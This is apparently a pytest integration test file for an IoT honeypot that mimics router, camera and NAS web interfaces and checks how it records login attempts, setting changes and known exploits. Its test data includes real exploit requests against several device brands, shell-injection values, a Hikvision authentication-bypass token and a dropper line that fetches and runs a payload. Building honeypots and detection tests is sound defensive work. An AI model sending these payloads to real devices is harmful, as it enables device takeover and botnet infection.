"""The device web interface honeypot against a browser's requests and known exploits."""

import asyncio
import base64
import http.client
from dataclasses import dataclass
from urllib.parse import quote, urlencode

import pytest

from honeypot.telemetry.events import Event, EventType
from tests.helpers import wait_for
from tests.integration.conftest import PluginStarter, RunningPlugin

FAST = {"failure_delay_seconds": 0}
FORM = "application/x-www-form-urlencoded"


@dataclass
class Reply:
    status: int
    headers: dict[str, str]
    body: bytes

    @property
    def text(self) -> str:
        return self.body.decode()


@dataclass
class Browser:
    running: RunningPlugin
    source: str = "127.0.0.1"
    cookie: str | None = None
    basic: str | None = None

    async def send(
        self,
        method: str,
        path: str,
        body: bytes | None = None,
        headers: dict[str, str] | None = None,
    ) -> Reply:
        sent = dict(headers or {})
        if self.cookie:
            sent["Cookie"] = self.cookie
        if self.basic:
            sent["Authorization"] = "Basic " + base64.b64encode(self.basic.encode()).decode()

        def exchange() -> Reply:
            client = http.client.HTTPConnection(
                "127.0.0.1", self.running.port(), timeout=5, source_address=(self.source, 0)
            )
            try:
                client.request(method, path, body, sent)
                response = client.getresponse()
                names = {name.lower(): value for name, value in response.getheaders()}
                return Reply(response.status, names, response.read())
            finally:
                client.close()

        return await asyncio.to_thread(exchange)

    async def get(self, path: str) -> Reply:
        return await self.send("GET", path)

    async def post(self, path: str, **fields: str) -> Reply:
        return await self.send("POST", path, urlencode(fields).encode(), {"Content-Type": FORM})

    async def login(self, password: str = "admin", *, username: str = "admin") -> Reply:  # noqa: S107
        reply = await self.post("/login.cgi", username=username, password=password)
        if "set-cookie" in reply.headers:
            self.cookie = reply.headers["set-cookie"].partition(";")[0]
        return reply


async def recorded(running: RunningPlugin, event_type: EventType) -> list[Event]:
    """Events so far, once the pipeline has passed all of them on."""
    stats = running.engine.pipeline.stats
    await wait_for(lambda: len(running.sink.events) == stats.accepted)
    return running.events(event_type)


async def findings(running: RunningPlugin) -> list[str]:
    """Rule ids of the device's own findings."""
    return [
        str(event.data["rule_id"])
        for event in await recorded(running, EventType.EXPLOIT_ATTEMPT)
        if str(event.data["rule_id"]).startswith("device-")
    ]


async def commands(running: RunningPlugin) -> list[Event]:
    return await recorded(running, EventType.COMMAND_EXECUTED)


# Logins


async def test_login_page_and_session(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", FAST)
    browser = Browser(running)
    front = await browser.get("/")
    assert front.status == 200
    assert front.headers["server"] == "httpd"
    assert "<title>Wireless Router - Log in</title>" in front.text
    assert (await browser.get("/status.html")).headers["location"] == "/login.html"
    assert (await browser.get("/nothing")).status == 404

    wrong = await browser.login("nope")
    assert wrong.status == 200
    assert "Wrong user name or password." in wrong.text
    accepted = await browser.login()
    assert (accepted.status, accepted.headers["location"]) == (302, "/status.html")
    status = await browser.get("/status.html")
    assert "192.168.1.1" in status.text
    assert "203.0.113.24" in status.text
    assert "{" not in status.text.partition("</style>")[2]

    attempts = await recorded(running, EventType.AUTHENTICATION_ATTEMPT)
    assert [(a.data["username"], a.data["password"]) for a in attempts] == [
        ("admin", "nope"),
        ("admin", "admin"),
    ]
    assert attempts[0].data["method"] == "form"
    assert len(await recorded(running, EventType.AUTHENTICATION_SUCCESS)) == 1

    assert (await browser.get("/logout.cgi")).headers["location"] == "/login.html"
    assert (await browser.get("/status.html")).status == 302


async def test_sessions_expire_and_belong_to_one_source(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", {**FAST, "session_timeout_seconds": 1})
    browser = Browser(running)
    await browser.login()
    assert (await browser.get("/status.html")).status == 200
    stolen = Browser(running, source="127.0.0.2", cookie=browser.cookie)
    assert (await stolen.get("/status.html")).status == 302
    await asyncio.sleep(1.1)
    assert (await browser.get("/status.html")).status == 302


async def test_every_page_renders(start_plugin: PluginStarter) -> None:
    from honeypot.deception.iot.web.devices import DEVICES

    for device in DEVICES.values():
        running = await start_plugin("device-web", {**FAST, "device": device.kind.value})
        browser = Browser(running)
        if device.basic_realm is None:
            await browser.login()
        else:
            browser.basic = "admin:12345"
        for page in device.pages:
            reply = await browser.get(page.path)
            assert reply.status == 200, page.path
            assert device.product_name in reply.text
            assert "{" not in reply.text.partition("</style>")[2]


async def test_camera_uses_basic_authentication(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", {**FAST, "device": "camera"})
    browser = Browser(running)
    refused = await browser.get("/snapshot.jpg")
    assert refused.status == 401
    assert refused.headers["www-authenticate"] == 'Basic realm="IP Camera"'
    browser.basic = "admin:wrong"
    assert (await browser.get("/")).status == 401
    browser.basic = "admin:12345"
    assert (await browser.get("/")).headers["location"] == "/live.html"
    picture = await browser.get("/snapshot.jpg")
    assert picture.headers["content-type"] == "image/jpeg"
    assert picture.body.startswith(b"\xff\xd8\xff\xe0")
    assert picture.body.endswith(b"\xff\xd9")
    methods = {e.data["method"] for e in await recorded(running, EventType.AUTHENTICATION_ATTEMPT)}
    assert methods == {"http-basic"}


async def test_basic_login_is_recorded_once_per_session(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", {**FAST, "device": "camera"})
    token = base64.b64encode(b"admin:admin").decode()

    def browse() -> list[int]:
        client = http.client.HTTPConnection("127.0.0.1", running.port(), timeout=5)
        statuses = []
        for path in ("/live.html", "/snapshot.jpg", "/system.html"):
            client.request("GET", path, headers={"Authorization": f"Basic {token}"})
            response = client.getresponse()
            response.read()
            statuses.append(response.status)
        client.close()
        return statuses

    assert await asyncio.to_thread(browse) == [200, 200, 200]
    assert len(await recorded(running, EventType.AUTHENTICATION_ATTEMPT)) == 1


# Settings


async def test_changes_are_kept_for_their_source_only(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", FAST)
    browser = Browser(running)
    await browser.login()
    saved = await browser.post("/internet.cgi", wan_type="DHCP", dns1="198.51.100.7", dns2="")
    assert "Settings saved." in saved.text
    assert 'value="198.51.100.7"' in (await browser.get("/internet.html")).text
    assert await findings(running) == ["device-dns-change", "device-settings-change"]
    evidence = (await recorded(running, EventType.EXPLOIT_ATTEMPT))[-1].data["evidence"]
    assert evidence == "dns1=198.51.100.7"

    # Saving the same values again changes nothing.
    await browser.post("/internet.cgi", wan_type="DHCP", dns1="198.51.100.7", dns2="")
    assert len(await findings(running)) == 2

    other = Browser(running, source="127.0.0.2")
    await other.login()
    assert "198.51.100.7" not in (await other.get("/internet.html")).text


async def test_values_are_escaped(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", {**FAST, "device": "nas"})
    browser = Browser(running)
    await browser.login()
    reply = await browser.post("/share.cgi", share_name='"><script>x</script>', access="<b>")
    assert "<script>" not in reply.text
    assert "<b>" not in reply.text
    added = await browser.post("/adduser.cgi", username="<i>eve</i>", password="secret1")
    assert "<i>" not in added.text


async def test_dns_change_on_the_page_of_another_model(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", FAST)
    path = "/dnscfg.cgi?dnsPrimary=198.51.100.7&dnsSecondary=198.51.100.8&dnsDynamic=0"
    assert (await Browser(running).get(path)).status == 404
    assert await findings(running) == ["device-dns-change"]


async def test_password_change_replaces_the_login(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", FAST)
    browser = Browser(running)
    await browser.login()
    fields = {"username": "admin", "new_password": "mine", "confirm_password": "mine"}
    wrong = await browser.post("/password.cgi", old_password="x", **fields)
    assert "The current password is wrong." in wrong.text
    changed = await browser.post("/password.cgi", old_password="admin", **fields)
    assert "Password changed." in changed.text
    assert await findings(running) == ["device-password-change"] * 2

    assert (await browser.login("admin")).status == 200
    assert (await browser.login("password")).status == 200
    assert (await browser.login("mine")).status == 302
    # Everyone else still finds the default password.
    assert (await Browser(running, source="127.0.0.2").login()).status == 302


async def test_added_user_can_log_in(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", {**FAST, "device": "nas"})
    browser = Browser(running)
    await browser.login()
    reply = await browser.post("/adduser.cgi", username="support", password="s3cret", role="User")
    assert "User added." in reply.text
    assert "<td>support</td>" in reply.text
    assert (await browser.login("s3cret", username="support")).status == 302
    for number in range(10):
        reply = await browser.post("/adduser.cgi", username=f"u{number}", password="x")
    assert "The user could not be added." in reply.text


async def test_configuration_backup(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", FAST)
    browser = Browser(running)
    assert (await browser.get("/config.bin")).status == 302
    await browser.login()
    await browser.post("/wireless.cgi", ssid="Mine\nuser9_name=x")
    backup = await browser.get("/config.bin")
    lines = backup.text.splitlines()
    assert "user1_password=admin" in lines
    assert "ssid=Mine user9_name=x" in lines
    (downloaded,) = await recorded(running, EventType.FILE_DOWNLOADED)
    assert downloaded.data["filename"] == "config.bin"
    assert downloaded.data["size"] == len(backup.body)
    rules = [e.data["rule_id"] for e in await recorded(running, EventType.SERVICE_ENUMERATED)]
    assert "device-config-download" in rules


async def test_firmware_upload_is_recorded_and_refused(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", {**FAST, "max_body_bytes": 4096})
    browser = Browser(running)
    await browser.login()
    head = (
        b"--b\r\nContent-Disposition: form-data; name=firmware; filename=fw.bin\r\n"
        b"Content-Type: application/octet-stream\r\n\r\n"
    )
    headers = {"Content-Type": "multipart/form-data; boundary=b"}
    reply = await browser.send("POST", "/upgrade.cgi", head + b"HDR0\r\n--b--\r\n", headers)
    assert "The file is damaged or not supported." in reply.text
    raw = {"Content-Type": "application/octet-stream"}
    await browser.send("POST", "/upgrade.cgi", b"HDR0", raw)
    # More than the body limit: the first part is still recorded.
    await browser.send("POST", "/upgrade.cgi", head + b"A" * 9000 + b"\r\n--b--\r\n", headers)

    first, second, third = await recorded(running, EventType.FILE_UPLOADED)
    assert (first.data["filename"], first.data["size"]) == ("fw.bin", 4)
    assert first.data["sha256"] == second.data["sha256"]
    assert third.data["truncated"]
    assert await findings(running) == ["device-firmware-upload"] * 3


async def test_restart_ends_the_login(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", FAST)
    browser = Browser(running)
    await browser.login()
    assert (await browser.get("/reboot.cgi")).headers["location"] == "/admin.html"
    assert "restarting" in (await browser.post("/reboot.cgi")).text
    assert (await browser.get("/status.html")).status == 302
    assert await findings(running) == ["device-reboot"]


# Commands


async def test_injection_in_the_ping_page(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", FAST)
    browser = Browser(running)
    await browser.login()
    plain = await browser.post("/ping.cgi", host="198.51.100.1")
    assert "100% packet loss" in plain.text
    assert await findings(running) == []

    reply = await browser.post("/ping.cgi", host="127.0.0.1;cat /etc/passwd")
    assert "root:x:0:0:root:/root:/bin/sh" in reply.text
    newline = await browser.post("/ping.cgi", host="127.0.0.1\nid")
    assert "uid=0(root)" in newline.text
    assert await findings(running) == ["device-command-injection"] * 2
    event = (await commands(running))[1]
    assert event.data["command"] == "ping -c 4 127.0.0.1;cat /etc/passwd"
    assert "command:recon" in event.tags


async def test_files_last_between_requests_of_one_source(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", FAST)
    browser = Browser(running)
    await browser.login()
    await browser.post("/ping.cgi", host=";echo owned > /www/x.txt")
    assert (await browser.get("/x.txt")).body == b"owned\n"
    assert (await Browser(running, source="127.0.0.2").get("/x.txt")).status == 404
    # A restart clears the files, which such devices keep in memory.
    await browser.post("/reboot.cgi")
    assert (await browser.get("/x.txt")).status == 404


async def test_a_patched_device_refuses_injections(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", {**FAST, "vulnerable": False})
    browser = Browser(running)
    await browser.login()
    for host in ("127.0.0.1;id", "$(id)", "a\nid"):
        assert "The address is not valid." in (await browser.post("/ping.cgi", host=host)).text
    assert await findings(running) == ["device-command-injection"] * 3
    exploit = await browser.get("/setup.cgi?todo=syscmd&cmd=id")
    assert exploit.status == 404
    assert (await findings(running))[-1] == "device-netgear-syscmd"
    assert await commands(running) == []


SYSTEM = base64.b64encode(b"id").decode()

EXPLOITS = [
    # device, method, path, body, headers, rule, output shown
    (
        "router",
        "POST",
        "/GponForm/diag_Form?images/",
        "XWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=`id`;id&ipv=0",
        {},
        "device-gpon-ping",
        True,
    ),
    (
        "router",
        "GET",
        "/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=cat+/etc/passwd;id&curpath=/"
        "&currentsetting.htm=1",
        None,
        {},
        "device-netgear-syscmd",
        True,
    ),
    (
        "router",
        "POST",
        "/HNAP1/",
        "",
        {"SOAPAction": '"http://purenetworks.com/HNAP1/GetDeviceSettings/`id`"'},
        "device-dlink-hnap",
        False,
    ),
    (
        "router",
        "POST",
        "/tmUnblock.cgi",
        "submit_button=&action=&ttcp_num=2&ttcp_size=2&ttcp_ip=-h+`id`&StartEPI=1",
        {},
        "device-linksys-ttcp",
        False,
    ),
    (
        "router",
        "GET",
        "/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(id)",
        None,
        {},
        "device-tplink-locale",
        False,
    ),
    (
        "router",
        "POST",
        "/boaform/admin/formPing",
        "target_addr=%3Bid&waninf=1_INTERNET_R_VID_154",
        {},
        "device-boaform-ping",
        True,
    ),
    (
        "router",
        "POST",
        "/cgi-bin/ViewLog.asp",
        "remote_submit_Flag=1&remote_host=%3Bid%3B%23&remoteSubmit=Save",
        {},
        "device-zyxel-log",
        False,
    ),
    (
        "camera",
        "PUT",
        "/SDK/webLanguage",
        '<?xml version="1.0" encoding="UTF-8"?><language>$(id)</language>',
        {},
        "device-hikvision-language",
        False,
    ),
    ("camera", "GET", "/shell?cd+/tmp;id", None, {}, "device-mvpower-shell", True),
    ("camera", "GET", "/board.cgi?cmd=id", None, {}, "device-vacron-board", True),
    (
        "camera",
        "POST",
        "/cgi-bin/supervisor/Factory.cgi",
        "action=white_led&brightness=$(id)",
        {},
        "device-avtech-brightness",
        False,
    ),
    (
        "nas",
        "GET",
        f"/cgi-bin/nas_sharing.cgi?user=messagebus&passwd=&cmd=15&system={SYSTEM}",
        None,
        {},
        "device-dlink-nas-sharing",
        True,
    ),
    (
        "nas",
        "GET",
        "/adv,/cgi-bin/weblogin.cgi?username=admin%27%3Bid+%23&password=asdf",
        None,
        {},
        "device-zyxel-nas-login",
        False,
    ),
]


@pytest.mark.parametrize(
    ("device", "method", "path", "body", "headers", "rule", "shown"),
    EXPLOITS,
    ids=[str(case[5]) for case in EXPLOITS],
)
async def test_known_exploits(
    start_plugin: PluginStarter,
    device: str,
    method: str,
    path: str,
    body: str | None,
    headers: dict[str, str],
    rule: str,
    shown: bool,
) -> None:
    running = await start_plugin("device-web", {**FAST, "device": device})
    sent = {"Content-Type": FORM, **headers} if body else headers
    data = body.encode() if body is not None else None
    reply = await Browser(running).send(method, path, data, sent)
    assert reply.status == 200
    assert (b"uid=0(root)" in reply.body) == shown
    assert await findings(running) == [rule]
    (command,) = await commands(running)
    assert "id" in str(command.data["command"])
    assert "command:recon" in command.tags

    # Another kind of device recognises the exploit but is not vulnerable to it.
    other = await start_plugin(
        "device-web", {**FAST, "device": "nas" if device != "nas" else "router"}
    )
    refused = await Browser(other).send(method, path, data, sent)
    assert refused.status in (404, 405)
    assert await findings(other) == [rule]
    assert await commands(other) == []


async def test_hikvision_output_is_read_from_the_web_root(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", {**FAST, "device": "camera"})
    browser = Browser(running)
    body = b"<language>$(id>webLib/x)</language>"
    assert (await browser.send("PUT", "/SDK/webLanguage", body)).status == 200
    assert (await browser.get("/x")).body.startswith(b"uid=0(root)")


async def test_hikvision_login_bypass(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", {**FAST, "device": "camera"})
    browser = Browser(running)
    backdoor = "?auth=YWRtaW46MTEK"
    users = await browser.get(f"/Security/users{backdoor}")
    assert "<userName>admin</userName>" in users.text
    picture = await browser.get(f"/onvif-http/snapshot{backdoor}")
    assert picture.headers["content-type"] == "image/jpeg"
    config = await browser.get(f"/System/configurationFile{backdoor}")
    assert "user1_password=admin" in config.text
    assert await findings(running) == ["device-hikvision-bypass"] * 3
    assert await recorded(running, EventType.AUTHENTICATION_ATTEMPT) == []
    (downloaded,) = await recorded(running, EventType.FILE_DOWNLOADED)
    assert downloaded.data["filename"] == "configurationFile"

    router = await start_plugin("device-web", FAST)
    assert (await Browser(router).get(f"/config.bin{backdoor}")).status == 302
    assert await findings(router) == ["device-hikvision-bypass"]


async def test_dropper_is_recorded_but_downloads_nothing(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", {**FAST, "device": "camera"})
    line = "cd /tmp;rm -rf *;wget http://198.51.100.9/jaws;chmod 777 jaws;sh jaws"
    reply = await Browser(running).get("/shell?" + quote(line, safe="/;:*"))
    assert "can't connect to remote host (198.51.100.9): Connection refused" in reply.text
    (command,) = await commands(running)
    assert command.data["command"] == line
    assert {"command:download", "command:execution"} <= set(command.tags)


# Protocol


async def test_unusual_requests(start_plugin: PluginStarter) -> None:
    running = await start_plugin("device-web", {**FAST, "max_body_bytes": 1024})
    browser = Browser(running)
    assert (await browser.send("DELETE", "/")).status == 405
    assert (await browser.get("/../../etc/passwd")).status == 400
    head = await browser.send("HEAD", "/")
    assert (head.status, head.body) == (200, b"")
    await browser.login()
    assert (await browser.send("POST", "/status.html", b"x" * 2000)).status == 413


async def test_custom_names(start_plugin: PluginStarter) -> None:
    running = await start_plugin(
        "device-web",
        {**FAST, "product_name": "AC1200 <Router>", "server": "mini_httpd", "credentials": []},
    )
    browser = Browser(running)
    front = await browser.get("/")
    assert "<title>AC1200 &lt;Router&gt; - Log in</title>" in front.text
    assert front.headers["server"] == "mini_httpd"
    assert (await browser.login()).status == 200
    assert await recorded(running, EventType.AUTHENTICATION_SUCCESS) == []
